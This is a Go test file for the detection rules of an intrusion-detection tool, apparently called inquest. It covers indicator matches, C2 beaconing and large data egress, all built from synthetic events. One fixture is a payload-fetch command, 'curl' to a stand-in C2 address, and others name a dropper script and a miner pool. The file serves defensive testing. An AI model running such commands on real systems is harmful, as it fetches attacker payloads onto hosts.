package detect

import (
	"fmt"
	"math/rand"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

func ioc(b *tb, typ, val, label string) string {
	e := b.add(0, event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": typ, "ioc_value": val, "label": label}})
	e.Time = time.Unix(0, 0).UTC()
	return e.ID
}

func TestIndicatorTraffic(t *testing.T) {
	b := newTB(t)
	ioc(b, "ip", "203.0.113.9", "c2")
	ioc(b, "ip", "198.51.100.7", "scanner")
	ioc(b, "domain", "pool.example.net", "miner pool")
	ioc(b, "sha256", "aa"+fmt.Sprintf("%062d", 0), "dropper")
	ioc(b, "filename", "dropper.sh", "dropper")
	ioc(b, "url", "http://203.0.113.9/a", "payload")
	b.add(h(30), event.NetConn, event.Event{PID: 1, DstIP: "203.0.113.9", DstPort: 443})
	b.add(h(30), event.NetConn, event.Event{SrcIP: "198.51.100.7", DstIP: "10.0.0.11", DstPort: 22, Attrs: kv{"direction": "in"}})
	b.add(h(31), event.DNSQuery, event.Event{Domain: "x.pool.example.net", SrcIP: "10.0.0.11"})
	b.add(h(31), event.DNSQuery, event.Event{Domain: "example.net", SrcIP: "10.0.0.11"}) // a parent is not the indicator
	b.add(h(31), event.DNSQuery, event.Event{Domain: "other.example.org", Answers: []string{"203.0.113.9"}})
	b.add(h(32), event.FileCreate, event.Event{Path: "/tmp/x", Attrs: kv{"sha256": "aa" + fmt.Sprintf("%062d", 0)}})
	b.add(h(32), event.FileCreate, event.Event{Path: "/tmp/dropper.sh"})
	b.add(h(33), event.Exec, event.Event{PID: 5, Exe: "/usr/bin/curl", Cmd: "curl http://203.0.113.9/a"})
	fs := only(b.run(), "indicator-traffic")
	if len(fs) != 7 {
		for _, f := range fs {
			t.Log(f.Summary)
		}
		t.Fatalf("%d findings", len(fs))
	}
	for _, f := range fs {
		if f.Events[len(f.Events)-1][:1] != "e" {
			t.Fatalf("the indicator that matched ends the evidence: %v", f.Events)
		}
		if f.First.Year() != 2026 {
			t.Fatalf("an indicator's date of 1970 leaked into the finding: %v", f.First)
		}
	}
}

func TestIndicatorTrafficSeverityAndNoise(t *testing.T) {
	b := newTB(t)
	ioc(b, "ip", "198.51.100.7", "scanner")
	b.add(h(30), event.NetConn, event.Event{SrcIP: "198.51.100.7", DstIP: "10.0.0.11", Attrs: kv{"direction": "in"}})
	b.add(h(30), event.NetConn, event.Event{DstIP: "198.51.100.8"})
	b.add(h(30), event.DNSQuery, event.Event{Domain: "example.net"})
	if f := one(t, b.run(), "indicator-traffic"); f.Severity != Medium {
		t.Fatalf("something connecting in from a listed address is a notice, not a sign of compromise: %+v", f)
	}
	b = newTB(t)
	b.add(h(30), event.NetConn, event.Event{DstIP: "203.0.113.9"})
	none(t, b.run(), "indicator-traffic")
}

func beacons(b *tb, dst string, n int, every, jitter time.Duration, port int) {
	r := rand.New(rand.NewSource(7))
	at := h(30)
	for i := 0; i < n; i++ {
		b.add(at, event.NetConn, event.Event{DstIP: dst, DstPort: port, SrcIP: "10.0.0.11", Attrs: kv{"direction": "out"}})
		at += every
		if jitter > 0 {
			at += time.Duration(r.Int63n(int64(2*jitter))) - jitter
		}
	}
}

func TestBeaconing(t *testing.T) {
	b := newTB(t)
	beacons(b, "203.0.113.9", 20, 60*time.Second, 4*time.Second, 443)
	f := one(t, b.run(), "beaconing")
	if f.Severity != Medium || f.Stage != C2 || f.Count != 20 || f.Attrs["dst"] != "203.0.113.9" || f.Confidence != 0.7 {
		t.Fatalf("%+v", f)
	}
}

func TestBeaconingNeedsRegularGapsToANewDestination(t *testing.T) {
	for name, build := range map[string]func(*tb){
		"seven connections": func(b *tb) { beacons(b, "203.0.113.9", 7, 60*time.Second, 0, 443) },
		"irregular gaps": func(b *tb) {
			r := rand.New(rand.NewSource(3))
			at := h(30)
			for i := 0; i < 20; i++ {
				b.add(at, event.NetConn, event.Event{DstIP: "203.0.113.9", DstPort: 443})
				at += time.Duration(5+r.Intn(600)) * time.Second
			}
		},
		"too fast":                func(b *tb) { beacons(b, "203.0.113.9", 30, 2*time.Second, 0, 443) },
		"too slow":                func(b *tb) { beacons(b, "203.0.113.9", 10, 8*time.Hour, 0, 443) },
		"dns":                     func(b *tb) { beacons(b, "203.0.113.9", 20, 60*time.Second, 0, 53) },
		"ntp":                     func(b *tb) { beacons(b, "203.0.113.9", 20, 60*time.Second, 0, 123) },
		"a host in the inventory": func(b *tb) { beacons(b, "10.0.0.12", 20, 60*time.Second, 0, 22) },
		"a destination used in the baseline": func(b *tb) {
			b.add(h(2), event.NetConn, event.Event{DstIP: "203.0.113.9", DstPort: 443})
			beacons(b, "203.0.113.9", 20, 60*time.Second, 0, 443)
		},
		"connections in": func(b *tb) {
			for i := 0; i < 20; i++ {
				b.add(h(30)+time.Duration(i)*time.Minute, event.NetConn, event.Event{DstIP: "203.0.113.9", Attrs: kv{"direction": "in"}})
			}
		},
	} {
		t.Run(name, func(t *testing.T) {
			b := newTB(t)
			build(b)
			none(t, b.run(), "beaconing")
		})
	}
}

func TestBeaconingCountsTwoLogsOfOneConnectionOnce(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 10; i++ {
		at := h(30) + time.Duration(i)*time.Minute
		b.add(at, event.NetConn, event.Event{PID: 1, DstIP: "203.0.113.9", DstPort: 443})
		b.add(at+500*time.Millisecond, event.NetConn, event.Event{DstIP: "203.0.113.9", DstPort: 443, Attrs: kv{"direction": "out"}})
	}
	f := one(t, b.run(), "beaconing")
	if f.Count != 10 {
		t.Fatalf("%d", f.Count)
	}
}

func TestLargeEgress(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 6; i++ {
		b.add(h(30)+time.Duration(i)*5*time.Minute, event.NetConn, event.Event{DstIP: "203.0.113.50", DstPort: 443, BytesOut: 12 << 20, Attrs: kv{"direction": "out"}})
	}
	f := one(t, b.run(), "large-egress")
	if f.Severity != High || f.Stage != Exfil || f.Technique != "T1048" || f.Attrs["bytes"] != fmt.Sprint(72<<20) {
		t.Fatalf("%+v", f)
	}
}

func TestEgressThatIsNotExfiltration(t *testing.T) {
	for name, build := range map[string]func(*tb){
		"small": func(b *tb) { b.add(h(30), event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: 10 << 20}) },
		"spread over days": func(b *tb) {
			for i := 0; i < 6; i++ {
				b.add(h(30)+time.Duration(i)*8*time.Hour, event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: 12 << 20})
			}
		},
		"to an internal address":     func(b *tb) { b.add(h(30), event.NetConn, event.Event{DstIP: "10.0.9.9", BytesOut: 200 << 20}) },
		"to a host in the inventory": func(b *tb) { b.add(h(30), event.NetConn, event.Event{DstIP: "10.0.0.12", BytesOut: 200 << 20}) },
		"to a usual destination": func(b *tb) {
			b.add(h(3), event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: 1 << 20})
			b.add(h(30), event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: 200 << 20})
		},
		"inbound": func(b *tb) {
			b.add(h(30), event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: 200 << 20, Attrs: kv{"direction": "in"}})
		},
	} {
		t.Run(name, func(t *testing.T) {
			b := newTB(t)
			build(b)
			none(t, b.run(), "large-egress")
		})
	}
	if !internal("10.1.2.3") || !internal("127.0.0.1") || !internal("169.254.1.1") || !internal("fe80::1") || internal("203.0.113.9") || internal("not-an-ip") {
		t.Fatal("internal")
	}
}

func TestMeanAndSpread(t *testing.T) {
	mean, sd := meanSD([]float64{2, 4, 4, 4, 5, 5, 7, 9})
	if mean != 5 || sd != 2 {
		t.Fatalf("%v %v", mean, sd)
	}
	if mean, sd := meanSD(nil); mean != 0 || sd != 0 {
		t.Fatal("empty")
	}
}
